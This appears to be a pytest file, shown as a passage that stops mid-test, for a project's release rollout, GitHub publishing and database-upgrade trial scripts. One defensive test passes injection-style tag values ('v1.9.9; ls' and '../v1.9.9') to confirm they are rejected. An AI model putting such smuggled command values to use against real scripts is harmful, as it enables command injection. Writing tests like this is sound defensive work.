"""A release is on trial before everyone is offered it (scripts/rollout.py), and an upgrade that loses or changes a record fails (scripts/upgrade_trial.py)."""
from __future__ import annotations

import base64
import copy
import io
import json
import os
import re
import shutil
import subprocess
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace

import pytest
import yaml

from scripts import land, release, rollout, upgrade_trial, upkeep
from scripts.issues.github import GitHub, Problem

ROOT = Path(__file__).resolve().parents[1]
NOW = datetime(2026, 12, 23, 12, tzinfo=UTC)


def _release(tag, *, hours=30, trial=False, name=None, draft=False, body="- One."):
    return {"id": int(tag.replace("v", "").replace(".", "")) if tag[1:2].isdigit() else 1, "tag_name": tag, "name": name or tag, "draft": draft, "body": body,
            "prerelease": trial, "published_at": (NOW - timedelta(hours=hours)).strftime("%Y-%m-%dT%H:%M:%SZ")}


def _run(tag, conclusion="success", *, branch="main", status="completed"):
    return {"display_title": f"Trial {tag}", "head_branch": branch, "status": status, "conclusion": conclusion, "html_url": "https://x/1"}


OLD, NEW = _release("v1.9.9", hours=300), _release("v1.10.0", trial=True)


@pytest.mark.parametrize("releases, runs, hurry, due, look", [
    ([NEW, OLD], [_run("v1.10.0")], "", "v1.10.0", False),
    ([OLD], [], "", "", False),
    ([NEW, OLD], [], "", "", True),                                                      # it should have been tried by now
    ([_release("v1.10.0", trial=True, hours=1), OLD], [], "", "", False),
    ([NEW, OLD], [_run("v1.10.0", None, status="in_progress")], "", "", True),
    ([NEW, OLD], [_run("v1.10.0", "failure")], "", "", True),
    ([NEW, OLD], [_run("v1.10.0", "failure"), _run("v1.10.0")], "", "", True),           # the newest trial counts
    ([NEW, OLD], [_run("v1.10.0"), _run("v1.10.0", "failure")], "", "v1.10.0", False),
    ([NEW, OLD], [_run("v1.10.0", branch="mine")], "", "", True),                        # a branch's workflow says what it likes
    ([NEW, OLD], [_run("v1.9.9")], "", "", True),
    ([_release("v1.10.0", trial=True, hours=2), OLD], [_run("v1.10.0")], "", "", False),
    ([_release("v1.10.0", trial=True, hours=2), OLD], [_run("v1.10.0")], "v1.10.0", "v1.10.0", False),
    ([_release("v1.10.0", trial=True, hours=2), OLD], [_run("v1.10.0", "failure")], "v1.10.0", "", True),
    ([_release("v1.10.0", trial=True, name="v1.10.0 (held back)"), OLD], [_run("v1.10.0")], "", "", False),
    ([_release("v1.10.0", trial=True, name="v1.10.0 (held back)"), OLD], [_run("v1.10.0")], "v1.10.0", "", True),
    ([_release("v1.9.8", trial=True), OLD], [_run("v1.9.8")], "", "", False),            # everyone's past it
    ([_release("v1.10.1", trial=True, hours=1), NEW, OLD], [_run("v1.10.0")], "", "", False),      # a newer one took its place
    ([_release("nightly", trial=True), OLD], [], "", "", False),
    # The one before it was stopped while it was on trial: what was wrong there is in it too, unless it says otherwise.
    ([_release("v1.10.1", trial=True), _release("v1.10.0", trial=True, name="v1.10.0 (taken back)"), OLD], [_run("v1.10.1")], "", "", True),
    ([_release("v1.10.1", trial=True), _release("v1.10.0", trial=True, name="v1.10.0 (held back)"), OLD], [_run("v1.10.1")], "v1.10.1", "", True),
    ([_release("v1.10.1", trial=True, body="- Puts right v1.10.0: units."), _release("v1.10.0", trial=True, name="v1.10.0 (taken back)"), OLD], [_run("v1.10.1")], "", "v1.10.1", False),
    ([_release("v1.10.2", trial=True, body="Puts right v1.10.1."), _release("v1.10.1", trial=True, name="v1.10.1 (held back)", body="Puts right v1.10.0."),
      _release("v1.10.0", trial=True, name="v1.10.0 (taken back)"), OLD], [_run("v1.10.2")], "", "v1.10.2", False),
    ([NEW, OLD, _release("v1.9.8", trial=True, name="v1.9.8 (taken back)")], [_run("v1.10.0")], "", "v1.10.0", False),      # long past
])
def test_when_a_release_is_offered_to_everyone(releases, runs, hurry, due, look):
    got, why, look_at_it = rollout.decide(releases, runs, "v1.9.9", NOW, hurry=hurry)
    assert (got, look_at_it) == (due, look), why


@pytest.fixture(autouse=True)
def images(monkeypatch):
    """The image registry: which release each tag that moves is."""
    where = {"latest": "1.9.9"}
    monkeypatch.setattr(rollout, "digest", lambda tag: where.get(tag, tag))
    monkeypatch.setattr(rollout, "refreshed", lambda version: [f"{version}-refreshed-20261221", f"{version}-refreshed-20261214"])
    return where


class _Hub:
    """GitHub's releases, as its documentation says they behave. `then` happens after the next change, as someone else's would."""

    def __init__(self, releases, *, latest="v1.9.9", schemas=None):
        self.releases, self.repository, self.latest = {r["id"]: copy.deepcopy(r) for r in releases}, "x/y", latest
        self.schemas, self.then, self.fail_after = schemas or {}, None, None

    def call(self, method, path, body=None):
        if path.startswith("contents/app/core/migrations"):
            return [{"name": n} for n in self.schemas.get(path.split("ref=")[1], ["063.sql"])]
        if method == "GET":
            return copy.deepcopy(list(self.releases.values()))
        if self.fail_after == 0:
            raise Problem("GitHub is having a bad day")
        self.fail_after = self.fail_after and self.fail_after - 1
        found = self.releases[int(path.split("/")[1])]
        if body.get("make_latest") == "true":
            if (found | body)["prerelease"]:
                raise Problem("GitHub refuses this")
            self.latest = found["tag_name"]
        found |= {k: v for k, v in body.items() if k != "make_latest"}
        if found["prerelease"] and self.latest == found["tag_name"]:
            self.latest = None
        then, self.then = self.then, None
        if then:
            then()
        return found

    def all(self):
        return list(self.releases.values())


def _due(hub):
    return rollout.decide(hub.all(), [_run("v1.10.0")], hub.latest, NOW)[0]


def test_a_release_goes_out_and_can_be_taken_back():
    hub = _Hub([NEW, OLD])
    rollout.promote(hub, "v1.10.0")
    assert hub.latest == "v1.10.0" == rollout.image(hub, hub.all()) and rollout.come_from(hub.all(), "") == ["v1.10.0"] and not _due(hub)
    for _ in range(2):      # and again, as when the run is started again after its image step failed
        rollout.hold(hub, "v1.10.0")
        assert hub.latest == "v1.9.9" == rollout.image(hub, hub.all()) and hub.releases[1100]["name"] == "v1.10.0 (taken back)" and not _due(hub)
    assert rollout.come_from(hub.all(), "") == ["v1.9.9", "v1.10.0"], "the next one is tried on whoever has the one that was taken back"
    assert rollout.come_from(hub.all(), "v1.10.0") == ["v1.9.9"]


OLDER = _release("v1.9.8", hours=400)


def test_a_release_that_everyone_has_is_tried_on_the_one_before():
    assert rollout.come_from([OLD, OLDER], "v1.9.9") == ["v1.9.8"] and rollout.come_from([OLDER], "v1.9.8") == []
    assert rollout.come_from([NEW, OLD, OLDER], "v1.10.0") == ["v1.9.9"] == rollout.come_from([NEW, OLD, OLDER], "")


@pytest.mark.parametrize("schema", ["063.sql", "064.sql"])
@pytest.mark.parametrize("stop", ["v1.10.0", "v1.9.9"])
def test_a_stop_wins_whenever_it_comes_and_whatever_breaks(images, stop, schema):
    """v1.10.0 is due, and it or the one before it is stopped: before, between or after any of the steps, while the run breaks off
    after any of them, and with the stop's own last step failing too. A complete run follows, as it does two hours later."""
    tried = 0
    for at in range(6):
        for broken_after in range(6):
            for unfinished_stop in (False, True):
                hub = _Hub([NEW, OLD, OLDER], schemas={"v1.10.0": [schema]})
                images["latest"] = "1.9.9"

                def halt():
                    to = rollout.hold(hub, stop)
                    if to and not unfinished_stop:
                        images["latest"] = to[1:]

                def offer(stop_at=None, broken_after=9):
                    """The job in rollout.yml: each step runs unless one before it failed, and the last one always does."""
                    due = failed = ""
                    for step in range(5):
                        if step == stop_at:
                            halt()
                        if step > broken_after:
                            continue      # the machine is gone
                        try:
                            if step == 0:
                                due = _due(hub)
                            elif step == 1 and due and not failed:
                                images["latest"] = due[1:]
                            elif step == 2 and due and not failed:
                                rollout.promote(hub, due)
                            elif step == 3 and (to := rollout.stray(hub, hub.all())):
                                images["latest"] = to[1:]
                        except Problem as problem:
                            failed = str(problem)
                    if stop_at == 5:
                        halt()
                offer(at, broken_after)
                offer()
                case = f"stop at {at}, broken after {broken_after}, unfinished stop {unfinished_stop}"
                stopped, given = hub.releases[int(stop[1:].replace(".", ""))], hub.releases[int(images["latest"].replace(".", ""))]
                tried += 1
                assert rollout.held(stopped) and stopped["prerelease"] and hub.latest != stop, case
                if stop == "v1.10.0":
                    assert hub.latest == "v1.9.9", case
                    # Left where it is only for servers that pulled it and can't go back.
                    assert given["tag_name"] == "v1.9.9" or (schema == "064.sql" and given["name"].endswith("(taken back)")), case
                elif hub.latest == "v1.10.0":      # it was everyone's before the stop, which says so
                    assert at >= 3 and images["latest"] == "1.10.0", case
                else:
                    assert hub.latest == "v1.9.8" and images["latest"] == "1.9.8", case
                assert not _due(hub), case
    assert tried == 72


def test_stopping_an_older_one_says_that_a_newer_one_is_out(capsys):
    rollout.hold(_Hub([_release("v1.10.0"), OLD], latest="v1.10.0"), "v1.9.9")
    assert "::warning::Everyone is offered v1.10.0, which was made after v1.9.9" in capsys.readouterr().out


def test_a_registry_that_doesnt_answer_doesnt_stop_a_stop(monkeypatch, images):
    def broken(tag):
        raise Problem("The image registry didn't answer")
    hub = _Hub([NEW, OLD])
    images["latest"] = "1.10.0"
    with monkeypatch.context() as patch:
        patch.setattr(rollout, "digest", broken)
        with pytest.raises(Problem):
            rollout.hold(hub, "v1.10.0")
    assert rollout.held(hub.releases[1100]) and not _due(hub), "and the run is red, so it's run again"
    assert rollout.hold(hub, "v1.10.0") == "v1.9.9" and hub.releases[1100]["name"] == "v1.10.0 (taken back)"


@pytest.mark.parametrize("notes, says", [
    ("- Puts right v1.10.0: units.", {"v1.10.0"}), ("- **Puts right v1.10.0 and\n  v1.10.1:** units.", {"v1.10.0", "v1.10.1"}), ("puts right 1.10.0, 1.10.1", {"v1.10.0", "v1.10.1"}),
    ("- Puts right the scroll position, wrong since v1.10.0.", set()), ("- Puts right v1.10.01.", {"v1.10.01"}), ("- Fixes v1.10.0.", set()), ("", set()),
])
def test_what_notes_say_they_put_right(notes, says):
    assert rollout.put_right(notes) == says


def test_an_image_isnt_moved_back_past_a_change_to_the_database():
    hub = _Hub([NEW, OLD], schemas={"v1.10.0": ["063.sql", "064.sql"]})
    rollout.hold(hub, "v1.10.0")      # nobody had it
    assert rollout.image(hub, hub.all()) == "v1.9.9" and hub.releases[1100]["name"] == "v1.10.0 (held back)"
    hub = _Hub([NEW, OLD], schemas={"v1.10.0": ["063.sql", "064.sql"]})
    rollout.promote(hub, "v1.10.0")
    rollout.hold(hub, "v1.10.0")
    assert hub.latest == "v1.9.9" and rollout.image(hub, hub.all()) == "v1.10.0", "servers that pulled it couldn't open their data with 1.9.9"
    hub.releases[1101] = _release("v1.10.1", trial=True, body="- Puts right v1.10.0.")
    rollout.promote(hub, "v1.10.1")
    assert rollout.image(hub, hub.all()) == "v1.10.1" and rollout.come_from(hub.all(), "") == ["v1.10.1"]


def test_holding_an_older_release_leaves_the_latest_alone():
    hub = _Hub([_release("v1.10.1"), _release("v1.10.0"), OLD], latest="v1.10.1")
    rollout.hold(hub, "v1.10.0")
    assert hub.latest == "v1.10.1" == rollout.image(hub, hub.all()) and rollout.come_from(hub.all(), "") == ["v1.10.1"]


def test_whatever_stops_halfway_is_finished_later():
    hub = _Hub([NEW, OLD])
    hub.fail_after = 1
    with pytest.raises(Problem):
        rollout.promote(hub, "v1.10.0")
    assert hub.latest == "v1.9.9" and not hub.releases[1100]["prerelease"]
    hub.fail_after = None
    # Or someone made 1.9.9 the latest by hand. Nothing here undoes that: it says so, and `now` offers it again.
    assert rollout.decide(hub.all(), [], hub.latest, NOW)[::2] == ("", True) and rollout.decide(hub.all(), [], hub.latest, NOW, hurry="v1.10.0")[0] == "v1.10.0"
    rollout.promote(hub, "v1.10.0")
    assert hub.latest == "v1.10.0" and not _due(hub)


@pytest.mark.parametrize("nth", [0, 1])
def test_a_hold_wins_over_an_offer_at_the_same_moment(nth):
    hub = _Hub([NEW, OLD])
    first = lambda: rollout.hold(hub, "v1.10.0")      # noqa: E731
    hub.then = first if nth == 0 else lambda: setattr(hub, "then", first)
    with pytest.raises(Problem):      # so the run fails, and its last step puts the image right
        rollout.promote(hub, "v1.10.0")
    assert hub.latest == "v1.9.9" == rollout.image(hub, hub.all()) and rollout.held(hub.releases[1100]) and hub.releases[1100]["prerelease"]


@pytest.mark.parametrize("nth", [0, 1])
def test_a_stop_of_the_one_before_wins_at_the_same_moment_too(nth):
    hub = _Hub([NEW, OLD, OLDER])
    first = lambda: rollout.hold(hub, "v1.9.9")      # noqa: E731
    hub.then = first if nth == 0 else lambda: setattr(hub, "then", first)
    with pytest.raises(Problem):
        rollout.promote(hub, "v1.10.0")
    assert hub.latest == "v1.9.8" and all(rollout.held(hub.releases[i]) for i in (1100, 199))


@pytest.mark.parametrize("schema, moves_to", [("063.sql", "v1.9.9"), ("064.sql", "")])
def test_an_image_that_had_moved_goes_back_unless_servers_cant(images, schema, moves_to):
    hub = _Hub([NEW, OLD], schemas={"v1.10.0": [schema]})
    images["latest"] = "1.10.0"      # and the run was cancelled there
    assert rollout.hold(hub, "v1.10.0") == moves_to and hub.releases[1100]["name"] == "v1.10.0 (taken back)" and rollout.stray(hub, hub.all()) == moves_to
    hub = _Hub([NEW, OLD], schemas={"v1.10.0": [schema]})
    images["latest"] = "1.9.9"
    assert rollout.hold(hub, "v1.10.0") == "" and hub.releases[1100]["name"] == "v1.10.0 (held back)" and rollout.stray(hub, hub.all()) == ""


def test_a_stopped_release_is_known_by_its_weekly_refreshes_too(images, monkeypatch):
    hub = _Hub([NEW, OLD, OLDER])
    images["latest"] = "1.9.9-refreshed-20261214"
    assert rollout.stray(hub, hub.all()) == ""                              # everyone's release, refreshed: right as it is
    assert rollout.hold(hub, "v1.9.9") == "v1.9.8" == rollout.stray(hub, hub.all())      # and until it has moved, it's said again
    images["latest"] = "1.9.8"
    assert rollout.stray(hub, hub.all()) == ""

    monkeypatch.undo()
    pages = {"": (["1.9.9", "1.9.9-refreshed-20261214", "11.9.9-refreshed-20261214", "1.9.9-refreshed-soon"], '</v2/x>; rel="next"'),
             "&last=1.9.9-refreshed-soon": (["1.9.90-refreshed-20261214", "1.9.9-refreshed-20261221"], None)}
    monkeypatch.setattr(rollout, "_registry", lambda path, about, method="GET": ({"Link": pages[path.partition("n=1000")[2]][1]}, json.dumps({"tags": pages[path.partition("n=1000")[2]][0]})))
    assert rollout.refreshed("1.9.9") == ["1.9.9-refreshed-20261221", "1.9.9-refreshed-20261214"]


@pytest.mark.parametrize("tag", ["v9.9.9", "", "../v1.9.9", "v1.9.9; ls"])
def test_only_a_release_that_exists_is_held(tag):
    hub = _Hub([NEW, OLD])
    for what in (rollout.hold, rollout.promote):
        with pytest.raises(Problem):
            what(hub, tag)
    assert hub.all() == [NEW, OLD]


CHANGES = "# C\n\n## Unreleased\n\n### A\n\n- One.\n\n## 1.9.9\n\n- Old.\n"
STOPPED = _release("v1.10.0", trial=True, name="v1.10.0 (taken back)")
DUE = dict(releases=[OLD], merged=[NOW - timedelta(hours=9)], main_passed=True, sign_in_checked=NOW - timedelta(days=5), changelog=CHANGES, underway=[], now=NOW, expected={})


@pytest.mark.parametrize("change, says", [
    ({}, None),
    ({"releases": [STOPPED, OLD]}, "nothing under Unreleased says"),                     # what was wrong is still on main
    ({"releases": [STOPPED, OLD], "changelog": CHANGES.replace("One.", "Puts right v1.10.01.")}, "nothing under Unreleased says"),
    ({"releases": [STOPPED, OLD], "changelog": CHANGES.replace("One.", "Puts right v1.10.0: the units.")}, None),
    ({"releases": [STOPPED, OLD], "changelog": CHANGES.replace("One.", "Puts right v1.10.0."), "expected": {"1.10.0": {"clinical_records.unit"}}}, "the owner says when"),
    ({"releases": [NEW, OLD]}, "on trial"),
    ({"releases": [_release("v1.9.9", hours=5)]}, "in the last day"),
    ({"merged": []}, "nothing new"),
    ({"merged": [NOW - timedelta(hours=9), NOW - timedelta(hours=1)]}, "last three hours"),
    ({"main_passed": False}, "CI hasn't passed"),
    ({"sign_in_checked": NOW - timedelta(days=19)}, "sign-in check"),
    ({"changelog": CHANGES.replace("- One.\n", "")}, "nothing under Unreleased"),
    ({"changelog": "# C\n\n## 1.9.9\n\n- Old.\n"}, "nothing under Unreleased"),
    ({"changelog": CHANGES.replace("### A", "<!-- not yet: waits for the scans -->\n### A")}, "says not yet"),
    ({"underway": ["#9"]}, "#9"),
    ({"expected": {"1.9.9": {"clinical_records.value_num"}}}, "the owner says when"),
    ({"expected": {"1.9.8": {"clinical_records.value_num"}}}, None),
])
def test_when_the_next_release_makes_itself(change, says):
    why = release.why_not(**DUE | change)
    assert (why == []) if says is None else (len(why) == 1 and says in why[0]), why


def test_the_version_after_this_one():
    assert release.next_version("1.9.9") == "1.9.10"


def test_a_run_from_before_main_moved_makes_nothing(monkeypatch):
    asked = []
    hub = SimpleNamespace(call=lambda *what: asked.append(what) or {"sha": "b" * 40})
    monkeypatch.setenv("GITHUB_SHA", "a" * 40)      # run again later, it has the rules of then
    assert "Start a new one" in release.make(hub, hub, NOW) and len(asked) == 1


def _workflow(name):
    return yaml.safe_load((ROOT / ".github/workflows" / name).read_text(encoding="utf-8"))


def test_nothing_offers_a_release_before_its_trial():
    meta = next(s for s in _workflow("docker.yml")["jobs"]["publish"]["steps"] if s.get("id") == "meta")["with"]
    assert "latest=false" in meta["flavor"] and "latest" not in meta["tags"] and "major" not in meta["tags"]
    steps = _workflow("desktop.yml")["jobs"]["release"]["steps"]
    assert steps[-2]["name"] == "Publish the release, on trial", "test_a_release_is_published_whole_or_not_at_all runs it"
    started = steps[-1]["run"]
    assert 'rollout.yml --repo "$GITHUB_REPOSITORY" --ref main -f action=trial -f tag="$GITHUB_REF_NAME"' in started
    jobs = _workflow("rollout.yml")["jobs"]
    offer = jobs["offer"]["steps"]
    runs = [s.get("run", "") for s in offer]
    assert next(i for i, r in enumerate(runs) if "imagetools" in r) < next(i for i, r in enumerate(runs) if "rollout promote" in r)
    # The steps that test_a_stop_wins_whenever_it_comes_and_whatever_breaks plays, in its order.
    assert [(s.get("if"), re.search(r"rollout \w+|imagetools create", s["run"])[0]) for s in offer if "run" in s] == [
        (None, "rollout now"), ("steps.due.outputs.promote", "imagetools create"), ("steps.due.outputs.promote", "rollout promote"),
        ("always()", "rollout stray"), ("always() && steps.stray.outputs.image", "imagetools create")]
    assert {"due", "stray"} <= {s.get("id") for s in offer} and jobs["hold"]["steps"][1]["id"] == "held"
    assert [s.get("if") for s in jobs["hold"]["steps"]] == [None, None, "steps.held.outputs.image", "steps.held.outputs.image"]
    for name in ("rollout.yml", "docker-refresh.yml"):
        assert not re.search(r"scripts\.\w+[^\n]*\|(?! tr -d)", (ROOT / ".github/workflows" / name).read_text(encoding="utf-8")), "a pipe hides that it failed"
    assert jobs["next"]["if"] == "github.ref == 'refs/heads/main' && (inputs.action == 'next' || (github.event_name == 'schedule' && vars.AUTO_RELEASE == 'on'))"


class _Publishing:
    """GitHub's releases for desktop.yml's publishing step, with GitHub's rule for immutable ones: once published, no file of
    theirs is added, changed or removed. The step's `gh` is this file's `_gh`, each call a new process."""

    def __init__(self, folder, releases):
        self.folder, self.state = folder, folder / "github.json"
        self.state.write_text(json.dumps({"releases": releases, "break": "", "did": []}))
        (folder / "work/release").mkdir(parents=True)
        for name in ("SHA256SUMS", "app.dmg", "install.sh"):
            (folder / "work/release" / name).write_text(f"the new {name}")
        (folder / "work/notes.md").write_text("- One.")
        (folder / "bin").mkdir()
        (folder / "bin/gh").write_text(f"#!{sys.executable}\n{_GH}")
        (folder / "bin/sha256sum").write_text(f"#!{sys.executable}\nimport hashlib, sys\nfor f in sys.argv[2:]:\n    print(hashlib.sha256(open(f, 'rb').read()).hexdigest() + '  ' + f)\n")
        (folder / "bin/sleep").write_text("#!/bin/sh\n")
        for tool in (folder / "bin").iterdir():
            tool.chmod(0o755)

    def run(self, breaks=""):
        self.state.write_text(json.dumps(self.now() | {"break": breaks}))
        step = next(s for s in _workflow("desktop.yml")["jobs"]["release"]["steps"] if s.get("name") == "Publish the release, on trial")
        env = {"PATH": f"{self.folder / 'bin'}:{os.environ['PATH']}", "GITHUB_REPOSITORY": "x/y", "GITHUB_REF_NAME": "v1.10.0", "STATE": str(self.state)}
        return subprocess.run(["bash", "--noprofile", "--norc", "-eo", "pipefail", "-c", step["run"]], cwd=self.folder / "work", env=env, capture_output=True, text=True)

    def now(self):
        return json.loads(self.state.read_text())

    def ours(self):
        return [r for r in self.now()["releases"] if r["tag_name"] == "v1.10.0"]


_GH = """
import hashlib, json, os, subprocess, sys
args, state = sys.argv[1:], json.load(open(os.environ["STATE"]))
releases, breaks = state["releases"], state["break"]
def done(answer=None, code=0):
    json.dump(state, open(os.environ["STATE"], "w"))
    if answer is not None and "--jq" in args:
        sys.exit(subprocess.run(["jq", "-r", args[args.index("--jq") + 1]], input=json.dumps(answer), text=True).returncode or code)
    sys.exit(code)
if args[0] == "api":
    method = args[args.index("--method") + 1] if "--method" in args else "GET"
    path = next(a for a in args if a.startswith("repos/")).split("?")[0].split("/")[3:]
    if breaks == "asking" and method == "GET":
        done(code=1)
    if method == "GET" and len(path) == 1:
        late = breaks == "late" and state.pop("late", 0) < 2 and any(r["draft"] for r in releases)
        if late:
            state["late"] = sum(1 for what, *_ in state["did"] if what == "LATE") + 1
            state["did"].append(["LATE", 9, True])
        done([r for r in releases if not (late and r["draft"])])
    found = next(r for r in releases if str(r["id"]) == path[1])
    if method == "GET":
        done(found["assets"])
    state["did"].append([method, found["id"], found["draft"]])
    if method == "DELETE":
        releases.remove(found)
        done()
    for how, field in zip(args, args[1:]):
        if how in ("-f", "-F") and breaks != "publishing":
            name, _, value = field.partition("=")
            assert name in ("draft", "prerelease", "make_latest")
            found[name] = {"true": True, "false": False}[value] if how == "-F" else value      # as gh does
    done(found, 1 if breaks in ("publishing", "the answer") else 0)
assert args[:2] == ["release", "create"] and "--verify-tag" in args and "--draft" in args
flags = {"--repo", "--title", "--notes-file"}
files = [a for i, a in enumerate(args[3:], 3) if not a.startswith("--") and args[i - 1] not in flags]
state["did"].append(["CREATE", 9, True])
new = {"id": 9, "tag_name": args[2], "draft": True, "prerelease": "--prerelease" in args, "assets": []}
releases.insert(0, new)
for file in files[:1] if breaks == "uploading" else files:
    content = open(file, "rb").read() + (b"!" if breaks == "a file" else b"")
    new["assets"].append({"name": os.path.basename(file), "state": "uploaded", "digest": "sha256:" + hashlib.sha256(content).hexdigest()})
done(code=1 if breaks == "uploading" else 0)
"""


@pytest.mark.skipif(sys.platform == "win32" or not shutil.which("jq"), reason="a workflow's own shell script, which runs on Linux")
@pytest.mark.parametrize("breaks", ["", "asking", "uploading", "a file", "publishing"])
def test_a_release_is_published_whole_or_not_at_all(tmp_path, breaks):
    """Whatever breaks, nobody sees a release without all its files, and running the job again puts it right."""
    old = {"id": 1, "tag_name": "v1.9.9", "draft": False, "prerelease": False, "assets": [{"name": "app.dmg", "state": "uploaded", "digest": "sha256:00"}]}
    github = _Publishing(tmp_path, [old])
    first = github.run(breaks)
    assert (first.returncode == 0) == (not breaks), first
    assert all(r["draft"] for r in github.ours()) == bool(breaks), "it's out although something broke"
    if breaks == "a file":
        assert "aren't the ones made here" in first.stdout
    again = github.run()
    (ours,), did = github.ours(), github.now()["did"]
    assert again.returncode == 0 and not ours["draft"] and ours["prerelease"] and ours["make_latest"] == "false", again
    assert {a["name"] for a in ours["assets"]} == {"SHA256SUMS", "app.dmg", "install.sh"} and old in github.now()["releases"]
    assert not any(what == "DELETE" and not draft for what, _, draft in did), "only a draft is thrown away"
    assert did[-1][0] == "PATCH" and [what for what, *_ in did].count("CREATE") == (2 if breaks in ("uploading", "a file", "publishing") else 1)


@pytest.mark.skipif(sys.platform == "win32" or not shutil.which("jq"), reason="a workflow's own shell script, which runs on Linux")
def test_a_draft_thats_listed_late_is_waited_for(tmp_path):
    github = _Publishing(tmp_path, [])
    assert github.run("late").returncode == 0
    (ours,), did = github.ours(), [what for what, *_ in github.now()["did"]]
    assert not ours["draft"] and did == ["CREATE", "LATE", "LATE", "PATCH"]


@pytest.mark.skipif(sys.platform == "win32" or not shutil.which("jq"), reason="a workflow's own shell script, which runs on Linux")
@pytest.mark.parametrize("breaks", ["", "the answer"])
def test_a_release_thats_out_keeps_the_files_people_have(tmp_path, breaks):
    """The job is run again after it published, with files that were built again and so aren't the same. It may have been told that
    publishing failed when it hadn't."""
    github = _Publishing(tmp_path, [])
    assert (github.run(breaks).returncode == 0) == (not breaks) and not github.ours()[0]["draft"]
    before = github.now()
    (tmp_path / "work/release/app.dmg").write_text("built again")
    assert (again := github.run()).returncode == 0 and "published already" in again.stdout and github.now() == before | {"break": ""}


def test_a_release_that_isnt_published_yet_is_nowhere_in_the_rollout():
    half = _release("v1.10.1", trial=True, draft=True) | {"published_at": None}
    hub = _Hub([half, NEW, OLD])
    assert [r["tag_name"] for r in rollout.published(hub)] == ["v1.10.0", "v1.9.9"]
    with pytest.raises(Problem, match="no release"):
        rollout.hold(hub, "v1.10.1")
    rollout.promote(hub, "v1.10.0")
    assert hub.latest == "v1.10.0" and rollout.stray(hub, rollout.published(hub)) == ""
    found = upkeep.releases(rollout.published(hub), [], "v1.10.0", ["v1.10.1", "v1.10.0"], "# C\n", NOW)
    assert len(found) == 1 and "v1.10.1 is tagged and has no release" in found[0][1]
    for script in ("rollout", "release", "upkeep"):
        text = (ROOT / f"scripts/{script}.py").read_text(encoding="utf-8")
        assert len(re.findall(r"['\"]releases\?", text)) == (script == "rollout"), "the list of releases is asked for in one place, which leaves drafts out"


def test_what_the_rollout_changes_can_be_changed_on_an_immutable_release():
    """GitHub locks a published release's files and tag. Its title, its notes and whether it's a pre-release or the latest stay free."""
    changed, call = set(), _Hub.call

    class Hub(_Hub):
        def call(self, method, path, body=None):
            if method != "GET":
                assert method == "PATCH" and re.fullmatch(r"releases/\d+", path)
                changed.update(body)
            return call(self, method, path, body)
    hub = Hub([NEW, OLD])
    rollout.promote(hub, "v1.10.0")
    rollout.hold(hub, "v1.10.0")
    assert changed == {"name", "prerelease", "make_latest"}


def test_the_rollout_only_runs_from_main_and_puts_no_input_in_a_command():
    text = (ROOT / ".github/workflows/rollout.yml").read_text(encoding="utf-8")
    jobs = yaml.safe_load(text)["jobs"]
    assert all("github.ref == 'refs/heads/main'" in job["if"] and "timeout-minutes" in job for job in jobs.values())
    assert all("${{" not in step.get("run", "") for job in jobs.values() for step in job["steps"])
    assert "write" not in jobs["trial"]["permissions"].values()
    assert "concurrency" not in jobs["hold"], "stopping a release waits for nothing"
    assert re.search(r"^permissions: \{\}$", text, re.M)


def test_only_the_next_release_can_be_started_without_naming_one(monkeypatch):
    jobs = _workflow("rollout.yml")["jobs"]
    due = next(s["run"] for s in jobs["offer"]["steps"] if s.get("id") == "due")
    assert '"$GITHUB_EVENT_NAME" != schedule' in due and due.index("rollout now") < due.index("else") < due.index("rollout decide")
    assert any('"${TAG:?' in s.get("run", "") for s in jobs["trial"]["steps"])
    monkeypatch.setattr(GitHub, "call", lambda *a, **k: [])
    for action in ("now", "hold"):
        with pytest.raises(Problem):
            rollout.main([action, ""])


def test_a_trial_of_nothing_fails():
    for name, job in (("ci.yml", "upgrade"), ("rollout.yml", "trial")):
        run = _workflow(name)["jobs"][job]["steps"][-1]["run"]
        assert run.index('versions="$(python') < run.index('[ -n "$versions" ] ||') < run.index("for from in $versions"), name
    assert "*.sh text eol=lf" in (ROOT / ".gitattributes").read_text(encoding="utf-8"), "Windows machines run install_release.sh"


def test_ci_tries_the_upgrade():
    jobs = _workflow("ci.yml")["jobs"]
    assert "upgrade" in jobs["ci-passed"]["needs"] and "scripts/upgrade_trial.py" in jobs["upgrade"]["steps"][-1]["run"]


BEFORE = {"sound": "ok", "loose": 0, "failed": [], "counts": {"clinical_records": 2, "sessions": 3, "chats": 2}, "migrations": [61, 63], "tables": {
    "clinical_records": {"columns": ["id", "profile_id", "title", "value_num"], "rows": [[1, 1, "a", 5.0], [2, 2, "b", None]]},
    "biometric_daily": {"columns": ["profile_id", "day", "metric_type", "source_name", "value"], "rows": [[1, "d", "steps", "Watch", 9]]}}}


def _after(change):
    after = copy.deepcopy(BEFORE)
    change(after["tables"], after)
    return after


@pytest.mark.parametrize("change, says", [
    (lambda t, a: None, None),
    (lambda t, a: t["clinical_records"]["rows"].reverse(), None),
    (lambda t, a: t["clinical_records"].update(columns=["title", "id"], rows=[["a", 1], ["b", 2]]), "is gone"),
    (lambda t, a: t["clinical_records"]["rows"].pop(), "1 of 2 rows are gone"),
    (lambda t, a: t["clinical_records"]["rows"].append([3, 1, "c", 1]), "1 rows appeared"),
    (lambda t, a: t["clinical_records"]["rows"][0].__setitem__(1, 2), "clinical_records.profile_id changed in 1 of 2"),
    (lambda t, a: t["biometric_daily"]["rows"][0].__setitem__(4, 10), "biometric_daily.value changed in 1 of 1"),
    (lambda t, a: t.pop("biometric_daily"), "biometric_daily is gone"),
    (lambda t, a: a.update(sound="row 3 missing from index"), "isn't sound"),
    (lambda t, a: a.update(loose=2), "point at something that's gone"),
    (lambda t, a: a.update(failed=["old-units"]), "a correction of stored data failed: old-units"),
    (lambda t, a: a.update(counts={"clinical_records": 2, "sessions": 0, "chats": 2, "new": 1}), None),
    (lambda t, a: a.update(counts={"clinical_records": 2, "sessions": 3}), "chats: 2 of 2 rows are gone"),
])
def test_what_an_upgrade_changed(change, says):
    found = upgrade_trial.compare(BEFORE, _after(change))
    assert (says is None and not found) or (says and says in "; ".join(found)), found


def test_a_change_made_on_purpose_is_named_and_excuses_nothing_else():
    after = _after(lambda t, a: (t["clinical_records"]["rows"][0].__setitem__(3, 6), t["clinical_records"]["rows"][0].__setitem__(1, 2)))
    assert upgrade_trial.compare(BEFORE, after, {"clinical_records.value_num"}) == ["clinical_records.profile_id changed in 1 of 2 rows"]


SAW = {("Alex", "/api/records?limit=1000"): {"allergies 1", "labs 2"}, ("Jordan", "/api/records?limit=1000"): {"labs 3"}}


@pytest.mark.parametrize("change, says", [
    ({}, None),
    ({"Alex": {"allergies 1", "labs 2", "labs 9"}}, None),
